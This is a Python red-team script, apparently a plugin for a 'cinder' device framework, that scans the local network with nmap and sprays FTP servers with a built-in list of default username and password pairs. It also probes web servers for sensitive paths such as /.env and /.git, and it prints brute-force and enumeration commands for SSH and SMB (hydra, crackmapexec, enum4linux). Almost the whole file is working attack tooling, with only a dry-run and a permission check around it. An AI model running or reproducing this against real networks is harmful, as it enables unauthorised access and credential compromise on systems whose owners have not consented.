"""NetHunter — red team network enumeration and credential spraying.

Scan the local network, then run targeted enumeration: FTP credential spray,
SSH recon, SMB enumeration, and HTTP path discovery.

Ported from Hackazillarex's Shark Jack Display payload.
"""

from __future__ import annotations

import json
import os
import subprocess

import cinder_api as api

FTP_CREDS = [
    "anonymous:", "anonymous:anonymous", "anonymous:email@example.com",
    "guest:", "guest:guest", "guest:password",
    "admin:admin", "admin:password", "admin:12345", "admin:123456",
    "ftp:ftp", "test:test", "test:password",
    "root:root", "root:toor", "root:password",
    "user:user", "user:password", "user:12345",
    "ftpuser:ftpuser", "ftpuser:password",
]

SCAN_PORTS = "21,22,53,88,135,139,389,443,445,1337,3268,3269,3389,5985,5986,8000,8080,8081,8082,8090,8443,8888,9000,5000,3000,9100"

HTTP_PORTS = [80, 1337, 8080, 8000, 8888, 3000, 5000, 9000, 8443, 443, 8081, 8082, 8090]

DEFAULT_PATHS = [
    "/admin", "/login", "/api", "/admin/login", "/wp-admin",
    "/administrator", "/phpmyadmin", "/console", "/panel",
    "/control", "/dashboard", "/.git", "/.env", "/config.php",
    "/web.config", "/robots.txt", "/backup", "/uploads",
    "/download", "/test", "/dev", "/debug",
]

scan_data = ""


def get_network(iface: str) -> tuple[str, str, str]:
    """Return (my_ip, gateway, cidr)."""
    my_ip = gateway = cidr = ""
    try:
        r = subprocess.run(
            f"ip -o -4 addr show {iface} | awk '{{print $4}}' | cut -d/ -f1",
            shell=True, capture_output=True, text=True, timeout=5,
        )
        my_ip = r.stdout.strip()
        r = subprocess.run(
            "ip route | awk '/default/ {print $3}'",
            shell=True, capture_output=True, text=True, timeout=5,
        )
        gateway = r.stdout.strip()
        r = subprocess.run(
            f"ip -4 route show dev {iface} | awk '/scope link/ {{print $1}}'",
            shell=True, capture_output=True, text=True, timeout=5,
        )
        cidr = r.stdout.strip()
    except Exception:
        pass

    if not cidr:
        try:
            r = subprocess.run(
                f"ip -4 addr show {iface} | grep inet | awk '{{print $2}}'",
                shell=True, capture_output=True, text=True, timeout=5,
            )
            cidr = r.stdout.strip().split("\n")[0]
        except Exception:
            pass

    return my_ip, gateway, cidr


def targets_by_port(port: str) -> list[str]:
    """Parse scan_data for hosts with a given port open."""
    targets = []
    current_ip = ""
    for line in scan_data.split("\n"):
        if "Nmap scan report for" in line:
            current_ip = line.split()[-1]
        if f"{port}/tcp" in line and "open" in line and current_ip:
            targets.append(current_ip)
    return targets


def do_scan(iface: str, out: list[str]) -> int:
    global scan_data

    my_ip, gateway, cidr = get_network(iface)
    if not cidr:
        api.log("!no network detected")
        return 2

    out.append(f"My IP:   {my_ip}")
    out.append(f"Gateway: {gateway}")
    out.append(f"Network: {cidr}")
    api.log(f"network: {cidr} (my IP: {my_ip})")

    # Ping sweep
    api.progress(15, "ping sweep")
    api.log("ping sweep...")
    r = api.run(["nmap", "-sn", cidr], timeout=120)
    live = len([l for l in r.stdout.split("\n") if "Nmap scan report" in l]) if r.ok else 0
    out.append(f"Live hosts: {live}")
    api.log(f"live hosts: {live}")

    # Port scan
    api.progress(30, f"scanning {live} hosts")
    api.log(f"scanning {live} hosts on {len(SCAN_PORTS.split(','))} ports...")
    r = api.run(["nmap", "-sS", "-p", SCAN_PORTS, "-sV", cidr], timeout=550)

    if r.ok:
        scan_data = r.stdout
        api.write_text("scan_raw.txt", scan_data)
    else:
        api.log(f"!scan failed")
        scan_data = ""
        return 5

    # Parse results
    out.append("")
    out.append("ENUMERATED HOSTS & SERVICES")
    out.append("=" * 40)
    current_ip = ""
    for line in scan_data.split("\n"):
        if "Nmap scan report for" in line:
            current_ip = line.split()[-1]
        if "/tcp" in line and "open" in line and current_ip:
            parts = line.split()
            port_proto = parts[0] if parts else ""
            service = parts[2] if len(parts) >= 3 else ""
            out.append(f"  {current_ip} | {port_proto} ({service})")

    api.progress(50, "scan complete")
    return 0


def do_ftp(out: list[str]) -> None:
    out.append("")
    out.append("=== FTP Credential Spray ===")
    targets = targets_by_port("21")
    if not targets:
        out.append("No FTP targets found")
        api.log("no FTP targets")
        return

    api.log(f"FTP spray: {len(targets)} target(s)")
    for ip in targets:
        if api.stop_requested():
            break
        out.append(f"")
        out.append(f"  [{ip}]")
        found = False
        for cred in FTP_CREDS:
            parts = cred.split(":", 1)
            user = parts[0]
            pw = parts[1] if len(parts) > 1 else ""
            try:
                r = subprocess.run(
                    ["curl", "-s", "--connect-timeout", "2", "-u", f"{user}:{pw}", f"ftp://{ip}/"],
                    capture_output=True, timeout=8,
                )
                if r.returncode in (0, 19):
                    out.append(f"    + {user}:{pw}")
                    api.log(f"FTP hit: {ip} {user}:{pw}")
                    found = True
            except Exception:
                continue
        if not found:
            out.append(f"    no valid creds found")


def do_ssh(out: list[str]) -> None:
    out.append("")
    out.append("=== SSH Reconnaissance ===")
    targets = targets_by_port("22")
    if not targets:
        out.append("No SSH targets found")
        api.log("no SSH targets")
        return

    api.log(f"SSH recon: {len(targets)} target(s)")
    for ip in targets:
        out.append(f"  [{ip}] SSH on port 22")
        out.append(f"    hydra -L users.txt -P pass.txt ssh://{ip}")
        out.append(f"    ssh-keyscan -t rsa {ip}")


def do_smb(out: list[str]) -> None:
    out.append("")
    out.append("=== SMB Enumeration ===")
    targets = targets_by_port("445")
    if not targets:
        out.append("No SMB targets found")
        api.log("no SMB targets")
        return

    api.log(f"SMB enum: {len(targets)} target(s)")
    for ip in targets:
        out.append(f"  [{ip}] SMB on port 445")
        out.append(f"    smbclient -L //{ip} -U '' -N")
        out.append(f"    smbmap -H {ip}")
        out.append(f"    enum4linux -a {ip}")
        out.append(f"    crackmapexec smb {ip}")


def do_http(out: list[str]) -> None:
    out.append("")
    out.append("=== HTTP Enumeration ===")

    for port in HTTP_PORTS:
        if api.stop_requested():
            break
        targets = targets_by_port(str(port))
        if not targets:
            continue

        for ip in targets:
            if api.stop_requested():
                break
            out.append(f"  [{ip}:{port}]")
            found = 0
            for path in DEFAULT_PATHS:
                try:
                    r = subprocess.run(
                        ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}",
                         "--max-time", "2", f"http://{ip}:{port}{path}"],
                        capture_output=True, text=True, timeout=5,
                    )
                    code = r.stdout.strip()
                    if code and code not in ("404", "000"):
                        out.append(f"    {path} (HTTP {code})")
                        found += 1
                except Exception:
                    continue
            if found == 0:
                out.append(f"    no common paths found")
            out.append(f"    ffuf -w wordlist.txt -u http://{ip}:{port}/FUZZ")


def main() -> int:
    try:
        args = json.loads(os.environ.get("CINDER_ARGS", "{}"))
    except ValueError:
        args = {}

    iface = str(args.get("iface", "wlan0")).strip()
    action = str(args.get("action", "scan")).strip().lower()

    valid_actions = ("scan", "ftp", "ssh", "smb", "http", "all")
    if action not in valid_actions:
        api.log(f"!invalid action: {action}")
        return 2

    if api.dry_run():
        api.log(f"dry-run: would run NetHunter {action} on {iface}")
        return 0

    try:
        api.require_active()
    except api.ActiveDenied as exc:
        api.log(f"!active denied: {exc}")
        return 3

    api.log(f"# NetHunter v1.0 — by Hackazillarex")
    out = ["NetHunter v1.0 — by Hackazillarex", "=" * 40]

    if action == "scan" or action == "all":
        rc = do_scan(iface, out)
        if rc != 0:
            return rc

    if action in ("ftp", "all") and scan_data:
        api.progress(60, "FTP spray")
        do_ftp(out)

    if action in ("ssh", "all") and scan_data:
        api.progress(70, "SSH recon")
        do_ssh(out)

    if action in ("smb", "all") and scan_data:
        api.progress(80, "SMB enum")
        do_smb(out)

    if action in ("http", "all") and scan_data:
        api.progress(90, "HTTP enum")
        do_http(out)

    if action != "scan" and not scan_data:
        api.log("!run scan first — no scan data loaded")
        return 2

    report = "\n".join(out) + "\n"
    api.write_text(f"nethunter_{action}.txt", report)
    api.log(report[-2000:] if len(report) > 2000 else report)
    api.progress(100, "done")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
